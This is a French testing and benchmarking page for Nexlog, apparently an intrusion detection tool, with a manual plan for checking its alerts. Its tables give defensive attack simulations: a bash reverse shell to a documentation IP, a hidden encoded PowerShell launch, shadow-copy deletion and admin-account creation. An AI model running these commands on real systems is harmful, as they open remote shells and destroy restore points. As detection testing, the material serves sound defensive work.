# Essais et mesures

## Ce qui est vérifié à chaque modification

GitHub relance tout à chaque envoi (`.github/workflows/verifications.yml`) :

| Essai | Contenu |
|---|---|
| Essais du code | 89 essais : règles, corrélation, exceptions, protocole, dates, mots de passe, archives |
| Fausses alertes | 270 jours d'activité ordinaire simulée |
| Attaques | 13 attaques simulées, trois variantes chacune |
| Dépendances | aucune faille connue dans la base RustSec |
| Debian 13, Debian 12, Ubuntu 24.04 | installation réelle, attaque réelle par SSH, coupures, mise à jour, restauration, désinstallation |
| Windows Server 2025 | installation par la commande de l'interface, actions suspectes réelles, désinstallation |

## Résultats

**Fausses alertes.** 270 jours simulés, 7 machines, 65 982 événements : **9 questions, aucune fausse alerte urgente**.
Soit une question par mois pour toute l'entreprise.

**Attaques simulées.** 39 essais sur 39 reconnus, avec quelqu'un de prévenu à chaque fois.

**Attaque réelle sur Debian 13.** Un pirate devine un mot de passe SSH, crée un compte administrateur, ajoute sa clé, pose
une tâche qui le rappelle, efface les journaux et arrête l'agent. Nexlog envoie **une seule alerte**, urgente, qui réunit
les huit étapes.

**Performances**, sur une machine virtuelle à 2 processeurs :

| Mesure | Résultat |
|---|---|
| Événements reçus, analysés et enregistrés | 63 000 par seconde sur 300 000 événements, encore 51 000 par seconde jusqu'à 2 millions |
| Mémoire du serveur | 10 Mo au démarrage, 27 Mo avec 2 millions d'événements en base |
| Processeur du serveur, 50 machines actives | moins de 0,1 % |
| Place sur le disque | 230 octets par événement |
| Préparation d'une page, 2 millions d'événements en base | 1 à 6 millisecondes ; 70 en filtrant les journaux par sujet |
| Recherche d'un mot absent dans 2 millions d'événements | 1,5 seconde |
| Du fait à l'enregistrement sur le serveur | 1,9 seconde en médiane, 2 secondes au plus (12 mesures) |
| Agent Linux | 9 à 13 Mo en mémoire, dont 0,9 Mo en propre ; 0,04 seconde de processeur en 3 minutes |
| Agent Windows | 9 Mo en mémoire, dont 2,3 Mo en propre ; 0,06 seconde de processeur en 2 minutes |

## Ce que ces chiffres ne disent pas

- **L'activité ordinaire et les attaques simulées ont été écrites par la même main que les règles.** Elles prouvent que rien
  n'est cassé, pas que le taux de fausses alertes sera le même chez un vrai client. Seules quelques semaines dans une vraie
  entreprise le diront.
- L'agent Windows a été essayé sur Windows Server 2025 seulement. Ni Windows 10, ni Windows 11, ni un contrôleur de domaine.
- Ni Red Hat, ni ses cousins, ni l'agent ARM n'ont été essayés sur une vraie machine.
- L'envoi d'e-mails a été vérifié avec un serveur de messagerie local, pas avec Gmail, OVH ou Microsoft 365.

## Plan d'essai sur votre infrastructure

À faire sur des machines d'essai : certaines actions créent des comptes ou suppriment des points de restauration.
L'e-mail d'une question part au bout d'une minute ; celui d'une alerte urgente, tout de suite.

Faits de suite sur la même machine, les essais 3 à 8 se rassemblent dans une seule alerte, qui finit par devenir
urgente. C'est voulu. Pour les voir séparément, classez l'alerte entre deux essais.

### Ce qui doit déclencher

| N° | Action | Résultat attendu |
|---|---|---|
| 1 | Réglages > E-mails > Tester mon installation | une question, puis un e-mail |
| 2 | Depuis une autre machine du réseau, 12 mots de passe faux en SSH, en bureau à distance ou sur un partage | « Quelqu'un essaie de deviner un mot de passe sur … » |
| 3 | Windows : `net user essai-nexlog Motdepasse-2026! /add`<br>Linux : `sudo useradd -m essai-nexlog` | « Un nouveau compte a été créé sur … » |
| 4 | Windows : `net localgroup Administrateurs essai-nexlog /add`<br>Linux : `sudo usermod -aG sudo essai-nexlog` | la même alerte se complète : « essai-nexlog » a reçu tous les droits |
| 5 | Linux : `echo '# essai' \| sudo tee /etc/cron.d/essai-nexlog` | « Un réglage sensible de … a changé », en quelques secondes |
| 6 | Linux : `sudo bash -c 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'` (adresse de documentation, rien ne répond ; Ctrl+C) | alerte urgente « Une commande dangereuse a été lancée sur … » |
| 7 | Windows : `powershell -NoProfile -WindowStyle Hidden -EncodedCommand ([Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('$a = 1; Write-Output "essai sans danger"')))` | alerte urgente « Un script caché s'est lancé sur … » |
| 8 | Windows, machine jetable : `vssadmin delete shadows /all /quiet` | alerte urgente « Vos fichiers sont peut-être en danger sur … » |
| 9 | Windows : `Stop-Service NexlogAgent`, Linux : `sudo systemctl stop nexlog-agent`, puis attendre 5 minutes | « La surveillance de … a été arrêtée » |
| 10 | Enchaîner 2 à 6 sur la même machine | une seule alerte : « Un pirate contrôle probablement … » |

### Ce qui doit rester silencieux

| N° | Action | Résultat attendu |
|---|---|---|
| 11 | Une faute de frappe dans un mot de passe, puis le bon | rien |
| 12 | Redémarrer une machine, verrouiller et déverrouiller une session | rien |
| 13 | `sudo apt upgrade`, ou une mise à jour de Windows | rien |
| 14 | `sudo systemctl restart nexlog-agent` | écarté : « La surveillance a repris aussitôt » |
| 15 | « Je vais intervenir », puis refaire 3 à 5 | écarté : « Intervention en cours » |

### Ce qui ne doit rien perdre

| N° | Action | Résultat attendu |
|---|---|---|
| 16 | Arrêter le serveur 10 minutes, créer un compte sur une machine, redémarrer le serveur | l'événement apparaît une fois dans Journaux |
| 17 | Débrancher une machine du réseau, créer un compte, rebrancher | idem |
| 18 | Sauvegarder, restaurer sur une autre machine avec la même adresse | les agents se reconnectent seuls |

Pour finir, retirez les traces : `net user essai-nexlog /delete`, ou `sudo userdel -r essai-nexlog` et
`sudo rm /etc/cron.d/essai-nexlog`.

## Tout rejouer

```bash
cargo test                                                                 # essais du code
cargo test -p nexlog-serveur mesures -- --nocapture                        # détail des fausses alertes et des attaques
outils/empaqueter.sh                                                       # fabrique les archives
sudo outils/ci/essai-docker.sh debian:13 dist/nexlog-linux-x86_64.tar.gz   # essai complet, nécessite docker
```

Sur Windows, dans une machine jetable et en administrateur :
`outils\ci\essai-windows.ps1 -Serveur nexlog-serveur.exe -Agent nexlog-agent.exe`.

Pour mesurer votre propre serveur, `nexlog-simulateur` enregistre de fausses machines et envoie des événements aussi vite
que possible :

```bash
cargo build --release -p nexlog-simulateur
sudo nexlog-serveur empreinte && sudo nexlog-serveur jeton 1 50
nexlog-simulateur preparer --serveur 192.168.1.10:8443 --empreinte … --jeton … --machines 50
nexlog-simulateur charge --evenements 300000
```
